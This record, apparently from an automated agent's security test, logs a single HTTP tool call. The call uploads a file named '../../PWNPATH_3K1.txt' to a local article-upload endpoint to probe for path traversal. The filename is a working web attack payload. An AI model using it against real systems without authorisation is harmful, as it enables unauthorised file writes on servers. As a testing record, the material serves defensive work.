# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"--BOUND\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\npathuser\r\n--BOUND\r\nContent-Disposition: form-data; name=\"email\"\r\n\r\npath@test.com\r\n--BOUND\r\nContent-Disposition: form-data; name=\"articleFile\"; filename=\"../../PWNPATH_3K1.txt\"\r\nContent-Type: text/plain\r\n\r\nPWNPATH_3K1\r\n--BOUND--\r\n","content-type":"multipart/form-data; boundary=BOUND","method":"POST","save-packet":true,"url":"http://127.0.0.1:32826/posts/upload-article.php"},"identifier":"upload_path_traversal_filename"}
```

